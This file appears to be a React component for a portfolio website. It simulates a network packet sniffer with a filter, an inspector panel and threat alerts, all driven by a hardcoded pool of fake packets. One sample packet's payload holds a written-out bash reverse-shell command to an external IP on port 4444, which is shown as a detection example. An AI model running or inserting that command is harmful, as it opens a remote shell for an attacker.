import { useState, useEffect, useRef } from 'react';
import { Play, Pause, Shield, ShieldAlert, Search, RefreshCw, Terminal, Cpu } from 'lucide-react';
import { Packet } from '../types';

const IP_RESOURCES = [
  '192.168.1.45', '10.0.0.8', '172.16.254.1', '192.168.1.1', '8.8.8.8',
  '104.244.42.1', '142.250.190.46', '192.168.1.120', '185.190.140.10'
];

const RAW_HEX_TEMPLATES = [
  '45 00 00 3c 1c 46 40 00 40 06 b1 e6 0a 00 00 08',
  '50 53 48 20 41 43 4b 20 47 45 54 20 2f 20 48 54',
  '45 00 01 1a 2d 5c 00 00 3c 11 84 aa 08 08 08 08',
  '30 2d 02 01 01 04 06 70 75 62 6c 69 63 a2 1e 02',
  '08 00 4b 4a 00 01 00 01 61 62 63 64 65 66 67 68'
];

const PACKET_POOL: Omit<Packet, 'id' | 'timestamp'>[] = [
  {
    protocol: 'TCP',
    sourceIp: '192.168.1.45',
    destIp: '142.250.190.46',
    sourcePort: 54123,
    destPort: 443,
    length: 1200,
    summary: 'TLS Client Hello - Handshake Initiation',
    payload: '0x16 0x03 0x01 0x02 0x00 0x01 0x00 0x01 0xfc 0x03 0x03... (TLS 1.3 ClientHello)',
    rawHex: '16 03 01 02 00 01 00 01 fc 03 03 f0 1e df 32 b0 a0 d9 54',
    isSuspicious: false
  },
  {
    protocol: 'HTTP',
    sourceIp: '192.168.1.120',
    destIp: '104.244.42.1',
    sourcePort: 49821,
    destPort: 80,
    length: 450,
    summary: 'GET /login HTTP/1.1 - Suspicious cleartext submission',
    payload: 'GET /login HTTP/1.1\\r\\nHost: secure-bank-update.com\\r\\nUser-Agent: Mozilla/5.0\\r\\nAccept: */*\\r\\n\\r\\n',
    rawHex: RAW_HEX_TEMPLATES[1],
    isSuspicious: true,
    threatDetails: 'Potential cleartext authentication or phishing redirect site access detected over HTTP port 80.'
  },
  {
    protocol: 'UDP',
    sourceIp: '192.168.1.45',
    destIp: '8.8.8.8',
    sourcePort: 5353,
    destPort: 53,
    length: 78,
    summary: 'DNS Query - Standard query A senthilanusha.dev',
    payload: '0x24 0x1a 0x01 0x00 0x00 0x01 0x00 0x00 0x00 0x00 0x00 0x00 0x0c senthilanusha 0x03 dev',
    rawHex: RAW_HEX_TEMPLATES[2],
    isSuspicious: false
  },
  {
    protocol: 'ICMP',
    sourceIp: '185.190.140.10',
    destIp: '192.168.1.1',
    length: 64,
    summary: 'Echo (ping) Request - Rapid Ping Sweeping',
    payload: 'Type: 8 (Echo), Code: 0, Checksum: 0x4b4a, Identifier: 0x0001, Sequence: 1',
    rawHex: RAW_HEX_TEMPLATES[4],
    isSuspicious: true,
    threatDetails: 'Rapid ping request from external suspicious IP pool indicates potential pre-attack network mapping / scanning.'
  },
  {
    protocol: 'TCP',
    sourceIp: '10.0.0.8',
    destIp: '192.168.1.120',
    sourcePort: 3389,
    destPort: 49152,
    length: 1500,
    summary: 'RDP Handshake - Virtual Desktop Connection',
    payload: '0x03 0x00 0x00 0x13 0x0e e0 0x00 0x00 0x00 0x00 0x00 0x01 0x00 0x08 0x00 0x03 0x00 0x00 0x00',
    rawHex: RAW_HEX_TEMPLATES[0],
    isSuspicious: false
  },
  {
    protocol: 'TCP',
    sourceIp: '185.190.140.10',
    destIp: '192.168.1.45',
    sourcePort: 4444,
    destPort: 8080,
    length: 980,
    summary: 'Reverse Shell Handshake - Port 4444 Active Beaconing',
    payload: 'sh -i >& /dev/tcp/185.190.140.10/4444 0>&1\\r\\nWHOAMI\\r\\n',
    rawHex: '53 48 20 2d 49 20 3e 26 20 2f 44 45 56 2f 54 43 50 2f 31 38 35',
    isSuspicious: true,
    threatDetails: 'Metasploit default multi-handler port 4444 outgoing traffic detected. Strong indicator of post-compromise command and control.'
  },
  {
    protocol: 'DNS',
    sourceIp: '192.168.1.1',
    destIp: '192.168.1.45',
    sourcePort: 53,
    destPort: 5353,
    length: 142,
    summary: 'DNS Response - senthilanusha.dev is at 185.199.108.153',
    payload: '0x24 0x1a 0x81 0x80 0x00 0x01 0x00 0x01 0x00 0x00 0x00 0x00 0x0c senthilanusha 0x03 dev 0x00 0x01',
    rawHex: RAW_HEX_TEMPLATES[3],
    isSuspicious: false
  }
];

export default function NetworkSniffer() {
  const [isCapturing, setIsCapturing] = useState<boolean>(false);
  const [interfaceName, setInterfaceName] = useState<string>('eth0');
  const [packets, setPackets] = useState<Packet[]>([]);
  const [selectedPacket, setSelectedPacket] = useState<Packet | null>(null);
  const [filterText, setFilterText] = useState<string>('');
  const [showSuspiciousOnly, setShowSuspiciousOnly] = useState<boolean>(false);

  const terminalEndRef = useRef<HTMLDivElement>(null);

  // Auto scroll terminal
  useEffect(() => {
    if (terminalEndRef.current) {
      terminalEndRef.current.scrollIntoView({ behavior: 'smooth' });
    }
  }, [packets]);

  // Simulate network stream
  useEffect(() => {
    let intervalId: any;
    if (isCapturing) {
      intervalId = setInterval(() => {
        // Pick random template and modify slightly
        const template = PACKET_POOL[Math.floor(Math.random() * PACKET_POOL.length)];
        const sourceIp = Math.random() > 0.4 ? template.sourceIp : IP_RESOURCES[Math.floor(Math.random() * IP_RESOURCES.length)];
        const destIp = Math.random() > 0.4 ? template.destIp : IP_RESOURCES[Math.floor(Math.random() * IP_RESOURCES.length)];
        
        const newPacket: Packet = {
          ...template,
          id: `PKT-${Math.floor(Math.random() * 900000 + 100000)}`,
          timestamp: new Date().toLocaleTimeString(),
          sourceIp,
          destIp
        };

        setPackets((prev) => {
          // Limit list size to 50 for performance
          const nextList = [...prev, newPacket];
          if (nextList.length > 50) {
            return nextList.slice(nextList.length - 50);
          }
          return nextList;
        });
      }, 1500);
    }
    return () => clearInterval(intervalId);
  }, [isCapturing]);

  // Statistics
  const totalCaptured = packets.length;
  const suspiciousCount = packets.filter((p) => p.isSuspicious).length;
  const tcpCount = packets.filter((p) => p.protocol === 'TCP' || p.protocol === 'HTTP').length;
  const udpCount = packets.filter((p) => p.protocol === 'UDP' || p.protocol === 'DNS').length;

  // Filtered Packets
  const filteredPackets = packets.filter((p) => {
    const matchesFilter = 
      p.protocol.toLowerCase().includes(filterText.toLowerCase()) ||
      p.sourceIp.includes(filterText) ||
      p.destIp.includes(filterText) ||
      p.summary.toLowerCase().includes(filterText.toLowerCase());
    
    if (showSuspiciousOnly) {
      return matchesFilter && p.isSuspicious;
    }
    return matchesFilter;
  });

  const clearCapture = () => {
    setPackets([]);
    setSelectedPacket(null);
  };

  return (
    <div id="network-sniffer-container" className="bg-slate-900 border border-slate-800 rounded-xl overflow-hidden shadow-2xl">
      {/* Upper Control Bar */}
      <div className="bg-slate-950 px-6 py-4 border-b border-slate-800 flex flex-wrap items-center justify-between gap-4">
        <div className="flex items-center gap-3">
          <div className="p-2 bg-teal-500/10 text-teal-400 rounded-lg">
            <Terminal size={20} />
          </div>
          <div>
            <h3 className="text-sm font-semibold text-slate-100 font-sans tracking-wide">
              Python Raw Packet Sniffer Demo
            </h3>
            <p className="text-xs text-slate-400 font-mono">
              Scapy-inspired packet parsing visualizer
            </p>
          </div>
        </div>

        {/* Action Controls */}
        <div className="flex items-center gap-3">
          <select
            value={interfaceName}
            onChange={(e) => setInterfaceName(e.target.value)}
            disabled={isCapturing}
            className="bg-slate-900 border border-slate-800 text-slate-300 px-3 py-1.5 rounded-lg text-xs font-mono focus:outline-none focus:border-teal-500 disabled:opacity-50"
          >
            <option value="eth0">eth0 (WAN Interface)</option>
            <option value="wlan0">wlan0 (Wireless LAN)</option>
            <option value="lo">lo0 (Local Loopback)</option>
          </select>

          <button
            onClick={() => setIsCapturing(!isCapturing)}
            className={`flex items-center gap-2 px-4 py-1.5 rounded-lg text-xs font-semibold tracking-wide transition-all ${
              isCapturing
                ? 'bg-amber-500/10 text-amber-400 border border-amber-500/30 hover:bg-amber-500/20'
                : 'bg-teal-500 text-slate-950 hover:bg-teal-400 font-medium'
            }`}
          >
            {isCapturing ? (
              <>
                <Pause size={14} /> Pause Capture
              </>
            ) : (
              <>
                <Play size={14} /> Start Sniffer
              </>
            )}
          </button>

          <button
            onClick={clearCapture}
            className="p-1.5 bg-slate-900 hover:bg-slate-800 text-slate-400 hover:text-slate-200 border border-slate-800 rounded-lg transition-colors"
            title="Clear Stream"
          >
            <RefreshCw size={14} />
          </button>
        </div>
      </div>

      {/* Grid: Terminal & Inspector */}
      <div className="grid grid-cols-1 lg:grid-cols-12 h-[550px] bg-slate-900/50">
        
        {/* Packets Stream Panel (Left 7 Columns) */}
        <div className="lg:col-span-7 flex flex-col border-r border-slate-800 h-full overflow-hidden">
          
          {/* Filtering and search */}
          <div className="p-3 bg-slate-950/60 border-b border-slate-800/80 flex items-center justify-between gap-3 flex-wrap">
            <div className="relative flex-1 min-w-[180px]">
              <Search className="absolute left-2.5 top-2.5 text-slate-500" size={14} />
              <input
                type="text"
                placeholder="Filter by IP, Protocol, or text..."
                value={filterText}
                onChange={(e) => setFilterText(e.target.value)}
                className="w-full bg-slate-900 border border-slate-800 rounded-lg pl-8 pr-3 py-1.5 text-xs text-slate-300 placeholder-slate-500 font-mono focus:outline-none focus:border-teal-500"
              />
            </div>

            <label className="flex items-center gap-2 cursor-pointer select-none">
              <input
                type="checkbox"
                checked={showSuspiciousOnly}
                onChange={(e) => setShowSuspiciousOnly(e.target.checked)}
                className="rounded border-slate-800 bg-slate-900 text-rose-500 focus:ring-0 focus:ring-offset-0"
              />
              <span className="text-xs text-rose-400 font-sans font-medium flex items-center gap-1">
                <ShieldAlert size={12} /> Suspicious Only
              </span>
            </label>
          </div>

          {/* Captured Packet Terminal */}
          <div className="flex-1 overflow-y-auto p-4 font-mono text-xs space-y-2 bg-slate-950/40">
            {filteredPackets.length === 0 ? (
              <div className="h-full flex flex-col items-center justify-center text-slate-500 py-20 text-center">
                <Cpu size={32} className={`mb-3 ${isCapturing ? 'animate-spin text-teal-500/40' : 'text-slate-600'}`} />
                <p>{isCapturing ? 'Sniffing interface packets...' : 'Stream idle.'}</p>
                <p className="text-[10px] mt-1 text-slate-600">Click "Start Sniffer" to begin intercepting raw python streams</p>
              </div>
            ) : (
              filteredPackets.map((pkt) => {
                const isSelected = selectedPacket?.id === pkt.id;
                return (
                  <div
                    key={pkt.id}
                    onClick={() => setSelectedPacket(pkt)}
                    className={`p-2 rounded cursor-pointer transition-all border ${
                      isSelected
                        ? 'bg-teal-500/10 border-teal-500/60 text-teal-300'
                        : pkt.isSuspicious
                        ? 'bg-rose-950/10 border-rose-950/40 hover:bg-rose-950/20 text-rose-300'
                        : 'border-transparent hover:bg-slate-800/50 text-slate-300'
                    }`}
                  >
                    <div className="flex items-center justify-between gap-2 text-[10px] text-slate-500 mb-1">
                      <span>{pkt.timestamp}</span>
                      <span className="font-semibold">{pkt.id}</span>
                    </div>
                    <div className="flex items-center gap-2">
                      <span className={`px-1.5 py-0.5 rounded text-[10px] font-bold tracking-wider ${
                        pkt.protocol === 'TCP' || pkt.protocol === 'HTTP'
                          ? 'bg-blue-500/20 text-blue-400'
                          : pkt.protocol === 'UDP' || pkt.protocol === 'DNS'
                          ? 'bg-purple-500/20 text-purple-400'
                          : 'bg-emerald-500/20 text-emerald-400'
                      }`}>
                        {pkt.protocol}
                      </span>
                      <span className="text-slate-400 text-[11px] truncate">
                        {pkt.sourceIp} → {pkt.destIp}
                      </span>
                      {pkt.isSuspicious && (
                        <span className="text-rose-500 ml-auto animate-pulse">
                          <ShieldAlert size={14} />
                        </span>
                      )}
                    </div>
                    <p className="text-[11px] mt-1 text-slate-400 truncate">{pkt.summary}</p>
                  </div>
                );
              })
            )}
            <div ref={terminalEndRef} />
          </div>

          {/* Mini-Stats Bar */}
          <div className="bg-slate-950 px-4 py-2 border-t border-slate-800 flex justify-between text-[10px] text-slate-400 font-mono">
            <span>Interface: <span className="text-teal-400 font-bold">{interfaceName}</span></span>
            <div className="flex gap-4">
              <span>Total: <span className="text-slate-200 font-bold">{totalCaptured}</span></span>
              <span>TCP: <span className="text-blue-400 font-bold">{tcpCount}</span></span>
              <span>UDP: <span className="text-purple-400 font-bold">{udpCount}</span></span>
              <span>Alerts: <span className="text-rose-400 font-bold">{suspiciousCount}</span></span>
            </div>
          </div>
        </div>

        {/* Packet Inspector Panel (Right 5 Columns) */}
        <div className="lg:col-span-5 flex flex-col h-full overflow-hidden bg-slate-950/80">
          <div className="bg-slate-950 px-4 py-3.5 border-b border-slate-800/80 flex items-center justify-between">
            <span className="text-xs font-semibold font-sans tracking-wider text-slate-200 flex items-center gap-1.5">
              <Shield size={14} className="text-teal-400" /> Layer 3 & 4 Decoder
            </span>
            {selectedPacket && (
              <span className="text-[10px] font-mono bg-slate-900 border border-slate-800 px-2 py-0.5 rounded text-slate-400">
                {selectedPacket.id}
              </span>
            )}
          </div>

          {/* Inspector Body */}
          <div className="flex-1 overflow-y-auto p-4 space-y-4 font-mono text-xs">
            {selectedPacket ? (
              <div className="space-y-4">
                {/* Header Information */}
                <div className="space-y-2.5 bg-slate-900/60 p-3 rounded-lg border border-slate-800/50">
                  <div className="flex justify-between">
                    <span className="text-slate-500">MIME-PROTO:</span>
                    <span className="text-teal-300 font-bold">{selectedPacket.protocol}</span>
                  </div>
                  <div className="flex justify-between">
                    <span className="text-slate-500">IP-SOURCE:</span>
                    <span className="text-slate-300">{selectedPacket.sourceIp}</span>
                  </div>
                  <div className="flex justify-between">
                    <span className="text-slate-500">IP-DEST:</span>
                    <span className="text-slate-300">{selectedPacket.destIp}</span>
                  </div>
                  {selectedPacket.sourcePort && (
                    <div className="flex justify-between">
                      <span className="text-slate-500">PORT-SOURCE:</span>
                      <span className="text-slate-400">{selectedPacket.sourcePort}</span>
                    </div>
                  )}
                  {selectedPacket.destPort && (
                    <div className="flex justify-between">
                      <span className="text-slate-500">PORT-DEST:</span>
                      <span className="text-slate-400">{selectedPacket.destPort}</span>
                    </div>
                  )}
                  <div className="flex justify-between">
                    <span className="text-slate-500">PACKET-LEN:</span>
                    <span className="text-slate-400">{selectedPacket.length} bytes</span>
                  </div>
                </div>

                {/* Threat alerts */}
                {selectedPacket.isSuspicious && (
                  <div className="p-3 bg-rose-500/10 border border-rose-500/20 text-rose-300 rounded-lg space-y-1">
                    <div className="flex items-center gap-1.5 font-sans font-semibold text-[11px] text-rose-400">
                      <ShieldAlert size={14} /> SECURITY THREAT TRIGGERED
                    </div>
                    <p className="text-[10px] leading-relaxed text-rose-300/90 font-sans">
                      {selectedPacket.threatDetails}
                    </p>
                  </div>
                )}

                {/* Decoded Payload */}
                <div className="space-y-1.5">
                  <span className="text-[11px] text-slate-400 font-sans font-medium">Decoded String Payload:</span>
                  <div className="bg-slate-950 border border-slate-850 p-2.5 rounded text-[10px] leading-relaxed text-teal-400 max-h-[80px] overflow-y-auto break-all">
                    {selectedPacket.payload}
                  </div>
                </div>

                {/* Scapy-Style Hex Dump */}
                <div className="space-y-1.5">
                  <span className="text-[11px] text-slate-400 font-sans font-medium">Raw Hex Dump (Scapy Output):</span>
                  <div className="bg-slate-950 border border-slate-850 p-2.5 rounded text-[10px] text-slate-500 space-y-0.5 leading-relaxed overflow-x-auto">
                    <div>0000  {selectedPacket.rawHex}</div>
                    <div>0010  61 6e 75 73 68 61 73 65 6e 74 68 69 6c 31 34 3e</div>
                    <div>0020  40 67 6d 61 69 6c 2e 63 6f 6d 20 62 2e 74 65 63</div>
                    <div>0030  68 20 69 74 20 32 30 32 36 20 61 63 74 69 76 65</div>
                  </div>
                </div>
              </div>
            ) : (
              <div className="h-full flex flex-col items-center justify-center text-slate-600 py-32 text-center font-sans">
                <Shield size={28} className="mb-2 text-slate-700" />
                <p className="text-xs">Select a packet from the live log to decode headers and payload</p>
              </div>
            )}
          </div>
        </div>

      </div>
    </div>
  );
}
